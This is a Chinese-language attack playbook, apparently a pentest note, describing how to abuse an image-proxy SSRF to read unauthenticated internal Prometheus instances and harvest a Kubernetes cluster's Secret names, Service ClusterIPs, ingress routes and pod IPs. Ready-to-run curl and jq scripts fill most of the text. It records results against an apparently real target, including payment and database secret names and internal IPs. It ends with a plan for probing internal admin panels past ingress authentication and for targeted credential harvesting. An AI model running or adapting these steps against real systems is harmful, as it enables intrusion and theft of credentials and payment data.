# Prometheus kube-state-metrics 指标收割（经 SSRF）：Secret 名称清单 + 全量 Service ClusterIP

> 本条聚焦「经 SSRF 匿名读 Prometheus 后，用 kube-state-metrics 指标把整个 K8s 集群变成可收割清单」。
> 与已有条目的分工：
> - `prometheus-api-v1-targets-config-unauth-via-ssrf-k8s-topolog`：prod/ops 的 /api/v1/targets + status/config（pod IP:端口）
> - `prometheus-mt-dev-query-label-kube-service-info-ingress-unau`：dev 的 query/label（kube_service_info / kube_ingress_path）
> - 本条：prod/dev/ops 三套覆盖 + **kube_secret_info（Secret 名称清单）** + status/tsdb、metadata、alertmanagers + **ClusterIP 直连实证**

## 1. 漏洞本质

三套 Prometheus（`prometheus.<cluster>.<env>.<brand>.pro`，本次为 mt-prod / mt-dev / mt-ops）
部署在 K8s 私有 ingress 上，**未挂任何认证**（无 basic auth / OAuth2 proxy / IP 白名单），
`/api/v1/*` 对整个集群内网匿名可读。

攻击链：

```
公网匿名 → GET-SSRF（图片代理 /cdn/images/<hash>/?url=，hash=缓存键）
        → prometheus.<cluster>.<env>.<brand>.pro/api/v1/*
        → kube-state-metrics 指标 → Secret 名称清单 / Service ClusterIP / ingress 路由 / pod IP:port
        → 用 ClusterIP 直连内部端口，绕 ingress 认证层
```

## 2. 前置条件

- 站上存在**可回显响应体**的 GET-SSRF（本例为自研 Django 图片代理 `/cdn/images/<任意hash>/?url=`，匿名可用）；
- SSRF 出口网络能解析并访问 `prometheus.<cluster>.<env>.<brand>.pro`；
- 本机若配了系统代理，必须 `curl --noproxy '*'`，否则 5xx/截断污染判定；
- url 与 PromQL 必须走 `curl -G --data-urlencode`，否则 `&` / `"` 截断查询串；
- hash 只是缓存键，**每次换随机值**避开 md5(url) 缓存。

## 3. 复现

```bash
HOST='https://<SSRF_HOST>'
PROM='http://prometheus.mt-prod.ue2.<brand>.pro'   # 再分别试 mt-dev / mt-ops

ssrf() { curl -sS --noproxy '*' -m 120 -G \
           --data-urlencode "url=$1" \
           "$HOST/cdn/images/$(openssl rand -hex 8)/"; }

# ① 阴性对照：不带 url → 404 "Image not found"（出站确由 url 驱动）
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  "$HOST/cdn/images/$(openssl rand -hex 8)/"

# ② 无鉴权判据：flags（任意 /api/v1/* 返回 success 即可）
ssrf "$PROM/api/v1/status/flags"
# => 200 application/json {"status":"success","data":{"web.enable-admin-api":"false","web.enable-lifecycle":"true",...}}

# ③ 抓取配置（认证方式：仅 ServiceAccount token 文件，无明文口令）
ssrf "$PROM/api/v1/status/config"          -o cfg.json
ssrf "$PROM/api/v1/status/tsdb"            -o tsdb.json
ssrf "$PROM/api/v1/metadata"               -o meta.json
ssrf "$PROM/api/v1/label/__name__/values"  -o names.json
ssrf "$PROM/api/v1/alertmanagers"          -o am.json

# ④ 全量 targets（体量最大，先落盘再解析）
ssrf "$PROM/api/v1/targets?state=active"   -o targets.json

# ⑤ 核心：kube-state-metrics 对象清单
ssrf "$PROM/api/v1/query?query=kube_secret_info"   -o sec.json      # Secret 名称清单
ssrf "$PROM/api/v1/query?query=kube_service_info"  -o svc.json      # 全量 Service ClusterIP
ssrf "$PROM/api/v1/query?query=kube_ingress_path"  -o ingress.json  # 域名→Service→port
ssrf "$PROM/api/v1/query?query=kube_node_info"     -o nodes.json    # 节点清单
ssrf "$PROM/api/v1/query?query=kube_pod_info"      -o pods.json     # pod→节点→IP

# ⑥ 三套环境都跑一遍（只差 cluster/env 段）
for c in mt-prod mt-dev mt-ops; do
  ssrf "http://prometheus.$c.ue2.<brand>.pro/api/v1/status/flags" | head -c 200; echo " <- $c"
done

# ⑦ 可达性实证：用泄露的 ClusterIP 直连内部端口，绕 ingress 认证层
ssrf 'http://<cluster_ip>:8123/ping'   # ClickHouse → 200 text/plain "Ok."
ssrf 'http://<cluster_ip>:80/'         # kafka-ui / argocd / 各管理面
```

## 4. 解析

```bash
# Secret 名称清单（按命名空间）
jq -r '.data.result[] | [.metric.namespace, .metric.secret] | @tsv' sec.json | sort -u

# Service → ClusterIP
jq -r '.data.result[] | [.metric.namespace, .metric.service, .metric.cluster_ip] | @tsv' svc.json | sort -u

# ingress 路由表
jq -r '.data.result[] | [.metric.host, .metric.namespace, .metric.service_name, .metric.service_port] | @tsv' ingress.json | sort -u

# targets → pod IP:port
jq -r '.data.activeTargets[] | [.labels.__meta_kubernetes_namespace,
        .labels.__meta_kubernetes_pod_name,
        .labels.__meta_kubernetes_pod_ip,
        .labels.__meta_kubernetes_pod_container_port_number,
        .scrapeUrl] | @tsv' targets.json | sort -u
```

Secret 名称按关键词排序，优先级依次为：
`argocd-initial-admin-secret` → `*-db` / `postgres*` / `*-credentials` → `*-secrets`（支付/签名）→ `keycloak-*` → `*-tls` / `*-token`。

## 5. 判据

| 现象 | 结论 |
|---|---|
| 无 url → 404 "Image not found" | SSRF 对照成立，出站由 url 驱动 |
| `/api/v1/status/flags` → 200 + `"status":"success"` | 该实例无鉴权 |
| `kube_secret_info` → data.result 含 namespace/secret | Secret 名称清单泄露 |
| `kube_service_info` → data.result 含 service/cluster_ip | 全量 ClusterIP 泄露 |
| `kube_ingress_path` → host/service_name/service_port 多条 | ingress 路由表泄露 |
| `/api/v1/targets` → 200 且 activeTargets 含 `__meta_kubernetes_pod_ip` | 工作负载 IP:端口地图泄露 |
| ClusterIP:port 经同一 SSRF → 200 | 绕过 ingress 直连成立，危害升级 |
| 401/403、跳转或 200 但是 HTML 登录页 | 有鉴权，**不要记成泄露** |

## 6. 本次实证内容（取样）

- 三套 `prometheus.mt-{prod,dev,ops}.ue2.*`：`status/flags`、`status/config`、`targets` 全部 200；
- `kube_secret_info` → **268 条 series**，含 `monitoring/argocd-initial-admin-secret`、
  `keycloak/keycloak-db`、`mt-payments/monkeytilt-payments-secrets`、多个 `*-connect-db`；
- `kube_service_info` → 全量 ClusterIP（本次示例：argocd-server 172.20.193.102、
  clickhouse-http 172.20.92.77、payments-api 172.20.206.20、rabbitmq、kafka、opensearch、nifi、ledger 等）；
- `kube_node_info` → 165 个节点；`kube_ingress_path` → 全量业务域名（含 EKS API endpoint）；
- `targets?state=active` → 5,519,636B，每条带 pod_ip / container_port / scrapeUrl；
- `rules` → `{"groups":[]}`；`alertmanagers` → 仅默认 receiver；
- **可达性实证**：`http://172.20.92.77:8123/ping` → 200 `"Ok."`，`172.20.0.0/16` Service CIDR 可直连。

## 7. 边界（别写成拿到口令）

- `kube_secret_info`、`kube_service_info` 等指标**只有标签（名称/命名空间/IP）没有值**；
- `status/config` 的认证是 `credentials_file: /var/run/secrets/kubernetes.io/serviceaccount/token`，
  **不含明文口令或证书**；
- rules 为空、alertmanager 只有默认 receiver，无告警配置可挖；
- 因此本面**不能直接给出 RDS 明文连接串**，交付物是「精确收割清单 + 可直连的 ClusterIP 表」；
- 想从名称走到值，需要额外立足点：k8s API 读 Secret 的 RBAC、Pod exec、或经 ClusterIP 打到的某个未鉴权管理面。

## 8. 拿到之后干什么

1. 用 ClusterIP 表逐个探活内部端口（80/8080/8000/8123/9000/9090/5432/6379/5672/9200），
   优先 argocd-server、kafka-ui、clickhouse、payments、ledger、nifi —— 这些常绕过 ingress 的 Okta/OIDC 层；
2. `kube_ingress_path` 的 `service_port` 直接给出后端真实端口；对外域名逐个试未鉴权；
3. Secret 名称清单用于判断凭据分布（哪个命名空间有什么库、哪个是支付签名），
   并在拿到任一读权限后立刻定向收割；
4. 与 `/api/v1/targets`、`status/config` 交叉，定位出款/账本服务；
5. 全程只读 GET，**不要**向 remote_write 写数据、不要调 `/-/reload` 或 admin API。

## 9. 失败常见原因

1. 系统代理劫持 → `--noproxy '*'`；
2. url / PromQL 未编码，`&`、`"` 截断 → `curl -G --data-urlencode`；
3. hash 命中旧缓存 → 每次 `openssl rand -hex 8`；
4. 该实例前面挂了 OAuth2 proxy / basic auth → 401 或 HTML 登录页，换另一套集群（prod/dev/ops）；
5. 未部署 kube-state-metrics → 先取 `/api/v1/label/__name__/values` grep `kube_`，
   没有就退回 `/api/v1/targets`；
6. targets 过大超时/截断 → 落盘 + `-m 120`，或 `?state=active&scrapePool=<job>` 分片，
   或改用 `/api/v1/targets/metadata`；
7. 直连 `prometheus.*` 超时（私有 ingress 解析到内部地址）→ 只能经 SSRF，这是正常现象不是失败。
